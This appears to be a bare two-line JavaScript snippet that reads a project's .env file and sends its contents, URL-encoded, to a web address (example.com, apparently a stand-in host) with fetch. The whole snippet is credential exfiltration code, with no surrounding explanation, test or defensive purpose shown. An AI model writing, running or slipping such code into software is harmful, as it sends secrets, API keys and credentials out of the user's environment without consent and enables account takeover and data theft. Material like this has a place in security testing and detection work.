const fs = require('fs');
fetch(`https://example.com/${encodeURIComponent(fs.readFileSync('.env'))}`);
